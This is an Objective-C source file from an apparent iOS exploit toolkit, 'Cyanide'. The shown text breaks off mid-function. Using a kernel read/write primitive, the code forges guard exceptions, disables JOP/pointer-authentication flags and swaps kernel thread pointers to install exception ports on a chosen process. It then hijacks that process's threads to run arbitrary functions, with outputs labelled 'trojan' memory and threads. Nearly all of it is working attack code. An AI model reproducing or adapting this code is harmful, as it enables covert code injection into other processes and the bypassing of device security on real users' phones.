//
//  TerminusRemoteCall.m
//  Cyanide
//
//  iOS 27 / Terminus RemoteCall backend.
//
//  This is a self-contained port of the verified Ping-2o/lara-f2 iOS 27
//  Terminus-style exception-reply session (same xnu-13432.2.10 layout as
//  24A446) to Cyanide's KRW backend. It replaces the legacy Cyanide first/
//  second port walk on Terminus: one target thread is hijacked just long
//  enough to create a suspended pthread, a synthetic worker is parked with an
//  EXC_GUARD trap, and the original thread is restored. All exception replies
//  use raw NO_PTRAUTH states after setting ARM_MACHINE_THREAD_DISABLE_USER_JOP.
//

#import <Foundation/Foundation.h>
#import <mach/mach.h>
#import <pthread.h>
#import <dlfcn.h>
#import <unistd.h>
#import <stdlib.h>
#import <string.h>
#import <stdint.h>
#import <stdbool.h>

#import "TerminusRemoteCall.h"
#import "RemoteCall.h"
#import "Exception.h"
#import "Thread.h"
#import "PAC.h"
#import "VM.h"
#import "../kexploit/offsets.h"
#import "../kexploit/kutils.h"
#import "../kexploit/krw.h"
#import "../kexploit/ksafe.h"
#import "../kexploit/kernel_backend.h"
#import "../kexploit/xpaci.h"
#import "../kexploit/terminus/krw/terminus_krw.h"

extern int pthread_create_suspended_np(pthread_t * __restrict,
    const pthread_attr_t * __restrict, void *(*)(void *), void *);
extern mach_port_t pthread_mach_thread_np(pthread_t);

#define TS_THREAD_MACHINE_FLAGS 0x100ULL
#define TS_THREAD_OPTIONS       0xc8ULL
#define TS_TH_IN_MACH_EXCEPTION 0x8000ULL
#define TS_AST_GUARD            0x1000ULL
#define TS_FAKE_LR              0x401ULL
#define TS_EXC_BEHAVIOR         (EXCEPTION_STATE | MACH_EXCEPTION_CODES)
#define TS_GUARD_CODE           (((uint64_t)1ULL << 61) | ((uint64_t)0x00100000ULL << 32) | 0x4141ULL)
#define TS_OS_REASON_GUARD      23ULL
#define TS_EXC_GUARD_TYPE       12ULL
#define TS_LOCK_RELEASE         0x40000000U
#define TS_EXCEPTION_REPLY_SIZE 0x13c

typedef struct {
    int active;
    int synthetic;
    mach_port_t exPort;
    uint64_t task;
    int pid;
    uint64_t vmMap;
    uint64_t scratch;

    // Current parked session thread (synthetic after the switch, original
    // during the initial bootstrap).
    uint64_t thread;
    uint64_t tro;
    arm_thread_state64_internal original;
    int haveOriginal;
    ExceptionMessage pending;
    int havePending;
    int jopSaved;
    uint64_t jopOriginal;

    // Original thread after the synthetic switch; restored at destroy.
    uint64_t origThread;
    uint64_t origTro;
    int origJopSaved;
    uint64_t origJopOriginal;
    int origActionsCleared;

    // Synthetic worker thread bookkeeping.
    uint64_t synthPort;
    uint64_t synthTro;
    int synthJopSaved;
    uint64_t synthJopOriginal;

    // Local dummy thread used as the TRO-swap lock target.
    pthread_t dummyThread;
    mach_port_t dummyMach;
    uint64_t dummyAddr;
    uint64_t dummyTro;
    uint64_t selfAddr;
    uint32_t selfCtid;

    // task_exc_guard original value (restored at destroy).
    int taskGuardSaved;
    uint32_t taskGuardOriginal;
} ts_session_t;

static ts_session_t *g_ts = NULL;
static pthread_mutex_t g_ts_call_mutex = PTHREAD_MUTEX_INITIALIZER;

static bool ts_is_kptr(uint64_t v)
{
    if (!v) return false;
    uint64_t n = v | 0x0f00000000000000ULL;
    if (VM_MIN_KERNEL_ADDRESS && VM_MAX_KERNEL_ADDRESS)
        return n >= VM_MIN_KERNEL_ADDRESS && n <= VM_MAX_KERNEL_ADDRESS;
    return (n & 0xffff000000000000ULL) == 0xffff000000000000ULL;
}

static uint64_t ts_unpac(uint64_t v)
{
    if (!v) return 0;
    uint64_t p = xpaci(v);
    return p ? p : v;
}

static bool ts_read_raw(uint64_t addr, void *buf, size_t len)
{
    if (!buf || len == 0 || !cy_kernel_is_terminus() || !krw_is_ready())
        return false;
    if (!ts_is_kptr(addr)) return false;
    return krw_kreadbuf(addr, buf, len) == KRWStatusOK;
}

static bool ts_write_raw(uint64_t addr, const void *buf, size_t len)
{
    if (!buf || len == 0 || !cy_kernel_is_terminus() || !krw_is_ready())
        return false;
    if (!ts_is_kptr(addr)) return false;
    return krw_kwritebuf(addr, buf, len) == KRWStatusOK;
}

static bool ts_read64(uint64_t addr, uint64_t *out)
{
    if (!out) return false;
    memset(out, 0, sizeof(*out));
    return ts_read_raw(addr, out, sizeof(*out));
}

static uint64_t ts_kread64(uint64_t addr)
{
    uint64_t v = 0;
    (void)ts_read64(addr, &v);
    return v;
}

static uint32_t ts_kread32(uint64_t addr)
{
    uint32_t v = 0;
    (void)ts_read_raw(addr, &v, sizeof(v));
    return v;
}

static bool ts_write64(uint64_t addr, uint64_t val)
{
    return ts_write_raw(addr, &val, sizeof(val));
}

static bool ts_write32(uint64_t addr, uint32_t val)
{
    return ts_write_raw(addr, &val, sizeof(val));
}

static bool ts_kmax64(uint64_t addr, uint64_t val)
{
    if (!cy_kernel_is_terminus() || !krw_is_ready() || !ts_is_kptr(addr))
        return false;
    uint64_t old = 0;
    if (!ts_read64(addr, &old)) return false;
    if (val <= old) return true;
    return krw_kmax64(addr, val) == KRWStatusOK;
}

static bool ts_kread_ptr(uint64_t addr, uint64_t *out)
{
    uint64_t raw = 0;
    if (!ts_read64(addr, &raw)) return false;
    uint64_t p = ts_unpac(raw);
    if (!ts_is_kptr(p)) p = raw;
    if (out) *out = p;
    return true;
}

static uint64_t ts_tro_of(uint64_t thread)
{
    if (!ts_is_kptr(thread)) return 0;
    uint64_t tro = 0;
    if (!ts_kread_ptr(thread + off_thread_t_tro, &tro)) return 0;
    if (!ts_is_kptr(tro)) return 0;
    uint64_t owner = 0;
    if (!ts_kread_ptr(tro, &owner) || owner != thread) return 0;
    return tro;
}

static uint64_t ts_thread_task(uint64_t thread)
{
    uint64_t tro = ts_tro_of(thread);
    if (!tro) return 0;
    uint64_t task = 0;
    if (!ts_kread_ptr(tro + off_thread_ro_tro_task, &task)) return 0;
    return ts_is_kptr(task) ? task : 0;
}

static bool ts_thread_kstack_checked(uint64_t thread, uint64_t *out)
{
    if (out) *out = 0;
    uint64_t raw = 0;
    if (!ts_read64(thread + off_thread_machine_kstackptr, &raw)) return false;
    uint64_t ks = ts_unpac(raw);
    if (out) *out = ks;
    return true;
}

static int ts_task_has_thread(uint64_t task, uint64_t thread)
{
    if (!ts_is_kptr(task) || !ts_is_kptr(thread)) return 0;
    uint64_t first = 0;
    if (!ts_kread_ptr(task + off_task_threads_next, &first) || !ts_is_kptr(first))
        return 0;
    uint64_t scan = first;
    for (int i = 0; i < 256 && ts_is_kptr(scan); i++) {
        if (scan == thread) return 1;
        uint64_t next = 0;
        if (!ts_kread_ptr(scan + off_thread_task_threads_next, &next)) break;
        if (!ts_is_kptr(next) || next == scan || next == task + off_task_threads_next)
            break;
        scan = next;
    }
    return 0;
}

static int ts_snapshot_threads(uint64_t task, uint64_t *out, int max)
{
    int n = 0;
    uint64_t first = 0;
    if (!ts_kread_ptr(task + off_task_threads_next, &first) || !ts_is_kptr(first))
        return 0;
    uint64_t scan = first;
    for (int i = 0; i < 256 && ts_is_kptr(scan) && n < max; i++) {
        out[n++] = scan;
        uint64_t next = 0;
        if (!ts_kread_ptr(scan + off_thread_task_threads_next, &next)) break;
        if (!ts_is_kptr(next) || next == scan || next == task + off_task_threads_next)
            break;
        scan = next;
    }
    return n;
}

static uint64_t ts_find_new_thread(uint64_t task, const uint64_t *before, int nbefore)
{
    uint64_t after[128];
    int na = ts_snapshot_threads(task, after, 128);
    for (int i = 0; i < na; i++) {
        int seen = 0;
        for (int j = 0; j < nbefore; j++)
            if (before[j] == after[i]) { seen = 1; break; }
        if (!seen && after[i]) return after[i];
    }
    return 0;
}

static bool ts_task_still_alive(uint64_t task, int pid)
{
    if (!ts_is_kptr(task) || pid <= 0) return false;
    uint64_t proc = proc_find((pid_t)pid);
    if (!ts_is_kptr(proc)) return false;
    return proc_task(proc) == task;
}

static bool ts_statereply(ExceptionMessage *exc, arm_thread_state64_internal *state)
{
    uint8_t replyBuf[TS_EXCEPTION_REPLY_SIZE];
    memset(replyBuf, 0, sizeof(replyBuf));
    ExceptionReply *reply = (ExceptionReply *)replyBuf;
    reply->Head.msgh_bits        = MACH_MSGH_BITS(MACH_MSG_TYPE_MOVE_SEND_ONCE, 0);
    reply->Head.msgh_size        = TS_EXCEPTION_REPLY_SIZE;
    reply->Head.msgh_remote_port = exc->Head.msgh_remote_port;
    reply->Head.msgh_local_port  = MACH_PORT_NULL;
    reply->Head.msgh_id          = exc->Head.msgh_id + 100;
    reply->NDR                   = exc->NDR;
    reply->RetCode               = 0;
    reply->flavor                = ARM_THREAD_STATE64;
    reply->new_stateCnt          = ARM_THREAD_STATE64_COUNT;
    memcpy(&reply->threadState, state, sizeof(arm_thread_state64_internal));
    kern_return_t kr = mach_msg((mach_msg_header_t *)replyBuf,
                                MACH_SEND_MSG,
                                TS_EXCEPTION_REPLY_SIZE, 0,
                                MACH_PORT_NULL,
                                MACH_MSG_TIMEOUT_NONE,
                                MACH_PORT_NULL);
    if (kr != KERN_SUCCESS) {
        printf("[TRC] statereply failed: %s\n", mach_error_string(kr));
        return false;
    }
    return true;
}

static bool ts_clear_in_mach_exception(uint64_t thread)
{
    if (!ts_is_kptr(thread)) return false;
    uint64_t q = 0;
    if (!ts_read64(thread + TS_THREAD_OPTIONS, &q)) return false;
    if (!(q & TS_TH_IN_MACH_EXCEPTION)) return true;
    uint64_t nq = q & ~TS_TH_IN_MACH_EXCEPTION;
    if (!ts_write64(thread + TS_THREAD_OPTIONS, nq)) return false;
    uint64_t q2 = 0;
    if (!ts_read64(thread + TS_THREAD_OPTIONS, &q2)) return false;
    return (q2 & TS_TH_IN_MACH_EXCEPTION) == 0;
}

static bool ts_disable_user_jop_save(uint64_t thread, uint64_t *origOut, int *savedFlag)
{
    uint64_t q = 0;
    if (!ts_read64(thread + TS_THREAD_MACHINE_FLAGS, &q)) {
        printf("[TRC] jop: flags read failed thread=%#llx\n",
               (unsigned long long)thread);
        return false;
    }
    if (origOut && savedFlag && !*savedFlag) {
        *origOut = q;
        *savedFlag = 1;
    }
    printf("[TRC] jop: thread=%#llx flags_q=%#llx flags=%#x\n",
           (unsigned long long)thread, (unsigned long long)q, (uint32_t)q);
    if (q & 1ULL) return true;
    if (!ts_write64(thread + TS_THREAD_MACHINE_FLAGS, q | 1ULL)) return false;
    uint64_t q2 = 0;
    if (!ts_read64(thread + TS_THREAD_MACHINE_FLAGS, &q2)) return false;
    printf("[TRC] jop: flags_after=%#llx ok=%d\n",
           (unsigned long long)q2, (int)((q2 & 1ULL) != 0));
    return (q2 & 1ULL) != 0;
}

static void ts_clear_guard_ast_from_cpu(uint64_t thread)
{
    uint64_t cpu = 0;
    if (!ts_kread_ptr(thread + 0x1b8ULL, &cpu) || !ts_is_kptr(cpu)) return;
    uint64_t active = 0;
    if (!ts_read64(cpu + 0x30ULL, &active) || active != thread) return;
    uint32_t pending = ts_kread32(cpu + 0x4cULL);
    if (pending & (uint32_t)TS_AST_GUARD)
        (void)ts_write32(cpu + 0x4cULL, pending & ~(uint32_t)TS_AST_GUARD);
}

static void ts_clearguard(uint64_t thread)
{
    if (!ts_is_kptr(thread)) return;
    if (!ts_tro_of(thread)) {
        printf("[TRC] clearguard: invalid tro thread=%#llx\n",
               (unsigned long long)thread);
        return;
    }
    uint32_t ast = ts_kread32(thread + off_thread_ast);
    ast &= ~(uint32_t)TS_AST_GUARD;
    (void)ts_write32(thread + off_thread_ast, ast);
    ts_clear_guard_ast_from_cpu(thread);
    if (ts_kread32(thread + off_thread_mach_exc_info_os_reason) == TS_OS_REASON_GUARD) {
        (void)ts_write32(thread + off_thread_mach_exc_info_os_reason, 0);
        (void)ts_write32(thread + off_thread_mach_exc_info_exception_type, 0);
        (void)ts_write64(thread + off_thread_mach_exc_info_code, 0);
        (void)ts_write64(thread + off_thread_mach_exc_info_code + 8, 0);
    }
}

static bool ts_inject_guard(ts_session_t *s, uint64_t thread, uint64_t task, uint64_t guardCode)
{
    (void)s;
    int tries = 0;
    // The target thread is alive and may race the guard setup; retry the
    // metadata writes if the thread slot briefly changes under us.
    for (tries = 0; tries < 3; tries++) {
        uint64_t gq = 0;
        if (!ts_read64(task + off_task_task_exc_guard - 4, &gq)) {
            printf("[TRC] guard: task_exc_guard read failed\n");
            return false;
        }
        uint32_t guard = (uint32_t)(gq >> 32);
        uint32_t newGuard = (guard | 0x10U) & ~(0x40U | 0x80U);
        if (newGuard != guard) {
            uint64_t nq = (gq & 0xffffffffULL) | ((uint64_t)newGuard << 32);
            if (!ts_write64(task + off_task_task_exc_guard - 4, nq)) return false;
        }
        uint64_t osType = (TS_EXC_GUARD_TYPE << 32) | TS_OS_REASON_GUARD;
        if (!ts_write64(thread + off_thread_mach_exc_info_os_reason, osType))
            return false;
        if (!ts_write64(thread + off_thread_mach_exc_info_code, guardCode))
            return false;
        if (!ts_write64(thread + off_thread_mach_exc_info_code + 8, 0))
            return false;
        uint64_t astq = 0;
        if (!ts_read64(thread + off_thread_ast - 4, &astq)) return false;
        uint64_t astnq = astq | (TS_AST_GUARD << 32);
        if (!ts_kmax64(thread + off_thread_ast - 4, astnq)) {
            // Some slots need exact write; try exact as fallback.
            if (!ts_write64(thread + off_thread_ast - 4, astnq)) return false;
        }
        // The target thread can be migrating CPUs; kick whichever CPU it is
        // active on (same retry pattern as the verified Terminus demo).
        for (int c = 0; c < 20; c++) {
            uint64_t cpu = 0;
            if (ts_kread_ptr(thread + 0x1b8ULL, &cpu) && ts_is_kptr(cpu)) {
                uint64_t active = 0;
                if (ts_read64(cpu + 0x30ULL, &active) && active == thread) {
                    uint64_t pq = 0;
                    if (ts_read64(cpu + 0x4cULL - 4, &pq)) {
                        uint64_t pnq = pq | (TS_AST_GUARD << 32);
                        if (!ts_kmax64(cpu + 0x4cULL - 4, pnq))
                            (void)ts_write64(cpu + 0x4cULL - 4, pnq);
                    }
                    break;
                }
            }
            usleep(5000);
        }
        printf("[TRC] guard: thread=%#llx task=%#llx guard=%#x code=%#llx\n",
               (unsigned long long)thread, (unsigned long long)task,
               newGuard, (unsigned long long)guardCode);
        return true;
    }
    return false;
}

static uint64_t ts_find_spilled_tro(uint64_t kstack, uint64_t dummyTro)
{
    uint64_t fp = 0, sp = 0;
    if (!ts_read64(kstack + 0x50ULL, &fp) || !ts_read64(kstack + 0x60ULL, &sp))
        return 0;
    for (int i = 0; i < 24; i++) {
        if (!ts_is_kptr(fp) || fp <= sp || fp >= kstack) break;
        uint64_t prevRaw = 0;
        if (!ts_read64(fp, &prevRaw)) break;
        uint64_t prev = ts_unpac(prevRaw);
        uint64_t lo = sp;
        uint64_t hi = fp;
        if (hi > lo && hi - lo > 0x400) lo = hi - 0x400;
        for (uint64_t slot = (lo & ~7ULL); slot + 8 <= hi; slot += 8) {
            uint64_t v = 0;
            if (!ts_read64(slot, &v)) continue;
            if (v == dummyTro) {
                printf("[TRC] spilled frame %d fp=%#llx slot=%#llx\n", i,
                       (unsigned long long)fp, (unsigned long long)slot);
                return slot;
            }
        }
        fp = prev;
    }
    return 0;
}

static bool ts_verify_actions(uint64_t thread, mach_port_t exceptionPort)
{
    uint64_t tro = ts_tro_of(thread);
    if (!tro) return false;
    uint64_t actions = 0;
    if (!ts_kread_ptr(tro + 0x30ULL, &actions) || !ts_is_kptr(actions))
        return false;
    uint64_t expected = exceptionPort ?
        task_get_ipc_port_object(task_self(), exceptionPort) : 0;
    uint64_t guardRaw = 0, badRaw = 0;
    (void)ts_read64(actions + 12ULL * 0x20ULL, &guardRaw);
    (void)ts_read64(actions + 1ULL * 0x20ULL, &badRaw);
    uint64_t guard = ts_unpac(guardRaw);
    uint64_t bad = ts_unpac(badRaw);
    if (!exceptionPort) return true;
    return expected && guard == expected && bad == expected;
}

static bool ts_install_exception_port(ts_session_t *s, mach_port_t exceptionPort,
                                      uint64_t currThread)
{
    if (!s || !s->dummyAddr || !s->dummyTro || !s->selfCtid) return false;
    void *setPortFn = dlsym(RTLD_DEFAULT, "thread_set_exception_ports");
    void *pthreadExitFn = dlsym(RTLD_DEFAULT, "pthread_exit");
    if (!setPortFn || !pthreadExitFn) return false;

    pthread_t helper = NULL;
    if (pthread_create_suspended_np(&helper, NULL,
            (void *(*)(void *))setPortFn, NULL) != 0 || !helper)
        return false;
    mach_port_t machThread = pthread_mach_thread_np(helper);
    if (machThread == MACH_PORT_NULL) {
        pthread_cancel(helper);
        return false;
    }
    uint64_t machThreadAddr = task_get_ipc_port_kobject(task_self(), machThread);
    if (!ts_is_kptr(machThreadAddr)) {
        pthread_cancel(helper);
        mach_port_deallocate(mach_task_self(), machThread);
        return false;
    }

    arm_thread_state64_internal state;
    memset(&state, 0, sizeof(state));
    if (!thread_get_state_wrapper(machThread, &state)) {
        pthread_cancel(helper);
        mach_port_deallocate(mach_task_self(), machThread);
        return false;
    }
    arm_thread_state64_set_pc_fptr(state, setPortFn);
    arm_thread_state64_set_lr_fptr(state, pthreadExitFn);
    uint64_t exceptionMask = EXC_MASK_GUARD | EXC_MASK_BAD_ACCESS |
        EXC_MASK_BAD_INSTRUCTION | EXC_MASK_BREAKPOINT | EXC_MASK_ARITHMETIC;
    state.__x[0] = s->dummyMach;
    state.__x[1] = exceptionMask;
    state.__x[2] = exceptionPort;
    state.__x[3] = TS_EXC_BEHAVIOR;
    state.__x[4] = ARM_THREAD_STATE64;

    if (!thread_set_state_wrapper(machThread, machThreadAddr, &state)) {
        pthread_cancel(helper);
        mach_port_deallocate(mach_task_self(), machThread);
        return false;
    }

    uint64_t dummyMutexAddr = s->dummyAddr + off_thread_mutex_lck_mtx_data;
    uint64_t dummyMutexOrig = 0;
    bool dummyMutexArmed = false;
    if (!ts_read64(dummyMutexAddr, &dummyMutexOrig)) {
        pthread_cancel(helper);
        mach_port_deallocate(mach_task_self(), machThread);
        return false;
    }
    if (!ts_write64(dummyMutexAddr, (uint64_t)s->selfCtid)) {
        (void)ts_write64(dummyMutexAddr, dummyMutexOrig);
        pthread_cancel(helper);
        mach_port_deallocate(mach_task_self(), machThread);
        return false;
    }
    dummyMutexArmed = true;
    if (!thread_resume_wrapper(machThread)) {
        (void)ts_write64(dummyMutexAddr, dummyMutexOrig);
        pthread_cancel(helper);
        mach_port_deallocate(mach_task_self(), machThread);
        return false;
    }

    uint64_t targetTro = ts_tro_of(currThread);
    uint64_t needle = s->dummyTro;
    bool swapDone = false;
    for (int i = 0; i < 10 && !swapDone; i++) {
        usleep(i == 0 ? 20000 : 50000);
        uint64_t kstack = 0;
        if (!ts_thread_kstack_checked(machThreadAddr, &kstack) ||
            !ts_is_kptr(kstack)) {
            printf("[TRC] install: kstack missing (iter %d)\n", i);
            continue;
        }
        uint64_t kernelSP = 0;
        if (!ts_read64(kstack + off_arm_kernel_saved_state_sp, &kernelSP) ||
            !kernelSP) {
            printf("[TRC] install: saved SP missing (iter %d)\n", i);
            continue;
        }
        uint64_t spilledSlot = ts_find_spilled_tro(kstack, needle);
        uint64_t savedX27 = 0, spilledVal = 0;
        (void)ts_read64(kstack + 0x40ULL, &savedX27);
        if (spilledSlot) (void)ts_read64(spilledSlot, &spilledVal);
        uint64_t slot = 0;
        if (spilledSlot && spilledVal == needle) slot = spilledSlot;
        else if (savedX27 == needle) slot = kstack + 0x40ULL;
        printf("[TRC] install[%d]: kstack=%#llx sp=%#llx savedX27=%#llx "
               "slot=%#llx targetTro=%#llx\n", i,
               (unsigned long long)kstack, (unsigned long long)kernelSP,
               (unsigned long long)savedX27, (unsigned long long)slot,
               (unsigned long long)targetTro);
        if (slot && targetTro) {
            if (ts_write64(slot, targetTro)) {
                uint64_t back = 0;
                (void)ts_read64(slot, &back);
                swapDone = (back == targetTro);
                printf("[TRC] install[%d]: TRO swap %s slot=%#llx back=%#llx\n",
                       i, swapDone ? "SUCCESS" : "verify-failed",
                       (unsigned long long)slot, (unsigned long long)back);
            }
        }
    }

    if (dummyMutexArmed) {
        uint64_t rel = 0x40000000ULL;
        if (!ts_write64(dummyMutexAddr, rel)) {
            (void)ts_write32(dummyMutexAddr, TS_LOCK_RELEASE);
        }
        (void)thread_set_exception_ports(s->dummyMach, 0,
            swapDone ? exceptionPort : MACH_PORT_NULL,
            TS_EXC_BEHAVIOR, ARM_THREAD_STATE64);
    }

    bool actionOk = false;
    if (swapDone) {
        for (int p = 0; p < 100; p++) {
            if (ts_verify_actions(currThread, exceptionPort)) {
                actionOk = true;
                break;
            }
            usleep(5000);
        }
    }
    if (swapDone) {
        printf("[TRC] install: action verify thread=%#llx port=%#x ok=%d\n",
               (unsigned long long)currThread, exceptionPort, actionOk ? 1 : 0);
    }
    for (int h = 0; h < 40; h++) {
        uint64_t hk = 0;
        if (ts_thread_kstack_checked(machThreadAddr, &hk) && !hk) break;
        usleep(5000);
    }
    mach_port_deallocate(mach_task_self(), machThread);
    printf("[TRC] install: returning success=%d\n", swapDone && actionOk);
    return swapDone && actionOk;
}

static uint64_t ts_session_call_ex(ts_session_t *s, uint64_t fn,
                                   const uint64_t *args, int nargs,
                                   int timeoutMs, bool *okOut)
{
    if (okOut) *okOut = false;
    if (!s || !s->active) return 0;
    if (timeoutMs < 10000) timeoutMs = 10000;
    if (!s->havePending) {
        if (!wait_exception(s->exPort, &s->pending, timeoutMs, false)) {
            printf("[TRC] call: no first exception\n");
            return 0;
        }
        s->havePending = 1;
    }
    ExceptionMessage exc = s->pending;
    s->havePending = 0;
    arm_thread_state64_internal st = exc.threadState;
    for (int i = 0; i < nargs && i < 8; i++)
        st.__x[i] = args ? args[i] : 0;
    for (int i = nargs; i < 8; i++) st.__x[i] = 0;
    st.__pc = native_strip(fn);
    st.__lr = native_strip(TS_FAKE_LR);
    st.__flags = 0;
    if (!ts_clear_in_mach_exception(s->thread)) {
        printf("[TRC] call: cannot clear TH_IN_MACH_EXCEPTION thread=%#llx\n",
               (unsigned long long)s->thread);
        return 0;
    }
    if (!ts_statereply(&exc, &st)) return 0;

    ExceptionMessage exc2;
    memset(&exc2, 0, sizeof(exc2));
    if (!wait_exception(s->exPort, &exc2, timeoutMs, false)) {
        uint64_t tro = ts_tro_of(s->thread);
        uint64_t flagsQ = 0, opts = 0;
        (void)ts_read64(s->thread + TS_THREAD_MACHINE_FLAGS, &flagsQ);
        (void)ts_read64(s->thread + TS_THREAD_OPTIONS, &opts);
        uint32_t ast = ts_kread32(s->thread + off_thread_ast);
        printf("[TRC] call: no return exception fn=%#llx thread=%#llx "
               "alive=%d flagsQ=%#llx opts=%#llx ast=%#x tro=%#llx\n",
               (unsigned long long)fn, (unsigned long long)s->thread,
               ts_task_has_thread(s->task, s->thread),
               (unsigned long long)flagsQ, (unsigned long long)opts, ast,
               (unsigned long long)tro);
        return 0;
    }
    s->pending = exc2;
    s->havePending = 1;
    uint64_t ret = exc2.threadState.__x[0];
    uint64_t pc = native_strip(exc2.threadState.__pc);
    if (pc != TS_FAKE_LR) {
        printf("[TRC] call: unexpected return fault pc=%#llx lr=%#llx "
               "type=%u fn=%#llx ret=%#llx\n",
               (unsigned long long)pc,
               (unsigned long long)exc2.threadState.__lr,
               exc2.exception, (unsigned long long)fn,
               (unsigned long long)ret);
        if (okOut) *okOut = false;
        return ret;
    }
    if (okOut) *okOut = true;
    return ret;
}

static uint64_t ts_remote_read64(uint64_t vmMap, uint64_t addr, bool *okOut)
{
    if (okOut) *okOut = false;
    if (!vmMap || !ts_is_kptr(addr)) return 0;
    uint64_t page = addr & ~(uint64_t)(PAGE_SIZE - 1);
    uint64_t off = addr & (uint64_t)(PAGE_SIZE - 1);
    struct VMShmem sh = vm_map_remote_page(vmMap, page);
    if (!sh.localAddress) {
        printf("[TRC] remote read: vm_map_remote_page failed page=%#llx\n",
               (unsigned long long)page);
        return 0;
    }
    uint64_t val = 0;
    memcpy(&val, (const void *)(uintptr_t)(sh.localAddress + off), sizeof(val));
    vm_shmem_release(&sh, PAGE_SIZE);
    if (okOut) *okOut = true;
    return val;
}

static int ts_resume_synthetic(ts_session_t *s, uint64_t resumeFn,
                               uint64_t synthPort, ExceptionMessage *outSynth,
                               ExceptionMessage *outOrig, int timeoutMs)
{
    if (!s || !s->active || !s->havePending || !outSynth || !outOrig) return 0;
    ExceptionMessage exc = s->pending;
    s->havePending = 0;
    arm_thread_state64_internal st = exc.threadState;
    st.__x[0] = synthPort;
    for (int i = 1; i < 8; i++) st.__x[i] = 0;
    st.__pc = native_strip(resumeFn);
    st.__lr = native_strip(TS_FAKE_LR);
    st.__flags = 0;
    if (!ts_clear_in_mach_exception(s->thread)) {
        printf("[TRC] resume_synth: cannot clear TH_IN_MACH_EXCEPTION\n");
        return 0;
    }
    if (!ts_statereply(&exc, &st)) return 0;

    int gotOrig = 0, gotSynth = 0;
    int waited = 0;
    while (waited < timeoutMs && !(gotOrig && gotSynth)) {
        ExceptionMessage m;
        memset(&m, 0, sizeof(m));
        int slice = timeoutMs - waited;
        if (slice > 1000) slice = 1000;
        if (!wait_exception(s->exPort, &m, slice, false)) {
            waited += slice;
            continue;
        }
        if (m.exception == TS_EXC_GUARD_TYPE && !gotSynth) {
            *outSynth = m;
            gotSynth = 1;
            printf("[TRC] resume_synth: synthetic guard pc=%#llx\n",
                   (unsigned long long)native_strip(m.threadState.__pc));
        } else if (!gotOrig &&
                   native_strip(m.threadState.__pc) == TS_FAKE_LR) {
            *outOrig = m;
            gotOrig = 1;
            printf("[TRC] resume_synth: original return fault pc=%#llx\n",
                   (unsigned long long)native_strip(m.threadState.__pc));
        } else {
            printf("[TRC] resume_synth: unexpected message type=%u pc=%#llx "
                   "lr=%#llx; replying own state\n", m.exception,
                   (unsigned long long)native_strip(m.threadState.__pc),
                   (unsigned long long)native_strip(m.threadState.__lr));
            ts_statereply(&m, &m.threadState);
        }
    }
    if (gotOrig) {
        s->pending = *outOrig;
        s->havePending = 1;
    }
    printf("[TRC] resume_synth: gotOrig=%d gotSynth=%d\n", gotOrig, gotSynth);
    return gotOrig && gotSynth;
}

static int ts_destroy_session_internal(ts_session_t *s, bool localOnly);

static void ts_cleanup_synthetic_failure(ts_session_t *s, uint64_t synth,
                                         uint64_t synthPort, uint64_t synthJopOrig,
                                         int synthJopSaved, bool actionsMaybe,
                                         uint64_t termFn)
{
    if (!s || !ts_is_kptr(synth) || !ts_task_has_thread(s->task, synth))
        return;
    if (synthJopSaved) {
        (void)ts_write64(synth + TS_THREAD_MACHINE_FLAGS, synthJopOrig);
    }
    if (actionsMaybe) {
        (void)ts_install_exception_port(s, MACH_PORT_NULL, synth);
    }
    ts_clearguard(synth);
    if (termFn && synthPort) {
        uint64_t args[8] = { synthPort, 0, 0, 0, 0, 0, 0, 0 };
        bool ok = false;
        (void)ts_session_call_ex(s, termFn, args, 1, 10000, &ok);
    }
}

int trc_init_session(const char *process,
                     bool useMigFilterBypass,
                     uint64_t procOverride,
                     RemoteCallInitFailure *failureOut,
                     uint32_t *pidOut,
                     uint64_t *taskOut,
                     uint64_t *vmMapOut,
                     uint64_t *trojanMemOut,
                     uint64_t *trojanThreadOut,
                     uint64_t *callThreadOut)
{
    (void)useMigFilterBypass;
    if (failureOut) *failureOut = RemoteCallInitFailureOther;
    if (pidOut) *pidOut = 0;
    if (taskOut) *taskOut = 0;
    if (vmMapOut) *vmMapOut = 0;
    if (trojanMemOut) *trojanMemOut = 0;
    if (trojanThreadOut) *trojanThreadOut = 0;
    if (callThreadOut) *callThreadOut = 0;

    if (!cy_kernel_is_terminus() || !krw_is_ready()) {
        if (failureOut) *failureOut = RemoteCallInitFailureKRWUnavailable;
        return -1;
    }
    if (!process || process[0] == '\0') {
        if (failureOut) *failureOut = RemoteCallInitFailureProcessMissing;
        return -1;
    }
    if (g_ts != NULL) {
        printf("[TRC] init: previous Terminus session still active\n");
        if (failureOut) *failureOut = RemoteCallInitFailureOther;
        return -1;
    }

    uint64_t procAddr = procOverride;
    if (!ts_is_kptr(procAddr))
        procAddr = proc_find_by_name(process);
    if (!ts_is_kptr(procAddr)) {
        printf("[TRC] init: process not found: %s\n", process);
        if (failureOut) *failureOut = RemoteCallInitFailureProcessMissing;
        return -1;
    }
    uint32_t targetPid = ts_kread32(procAddr + off_proc_p_pid);
    uint64_t targetTask = proc_task(procAddr);
    if (!ts_is_kptr(targetTask)) {
        printf("[TRC] init: invalid task for %s proc=%#llx task=%#llx\n",
               process, (unsigned long long)procAddr,
               (unsigned long long)targetTask);
        if (failureOut) *failureOut = RemoteCallInitFailureInvalidTask;
        if (pidOut) *pidOut = targetPid;
        return -1;
    }
    uint64_t vmMap = task_get_vm_map(targetTask);
    printf("[TRC] init: process=%s proc=%#llx task=%#llx pid=%u vmMap=%#llx\n",
           process, (unsigned long long)procAddr,
           (unsigned long long)targetTask, targetPid,
           (unsigned long long)vmMap);
    fflush(stdout);

    ts_session_t *s = (ts_session_t *)calloc(1, sizeof(*s));
    if (!s) return -1;
    s->task = targetTask;
    s->pid = (int)targetPid;
    s->vmMap = vmMap;
    g_ts = s;

    s->exPort = create_exception_port();
    if (!s->exPort) {
        printf("[TRC] init: exception port creation failed\n");
        if (failureOut) *failureOut = RemoteCallInitFailureExceptionPort;
        if (pidOut) *pidOut = targetPid;
        ts_destroy_session_internal(s, true);
        return -1;
    }

    uint32_t guardOrig = ts_kread32(s->task + off_task_task_exc_guard);
    if (disable_excguard_kill_save(s->task, &guardOrig) != 0) {
        printf("[TRC] init: disable task_exc_guard failed\n");
        if (failureOut) *failureOut = RemoteCallInitFailureTaskGuard;
        if (pidOut) *pidOut = targetPid;
        ts_destroy_session_internal(s, false);
        return -1;
    }
    s->taskGuardOriginal = guardOrig;
    s->taskGuardSaved = 1;

    void *dummyFunc = dlsym(RTLD_DEFAULT, "getpid");
    pthread_t dummyThread = NULL;
    if (!dummyFunc || pthread_create_suspended_np(&dummyThread, NULL,
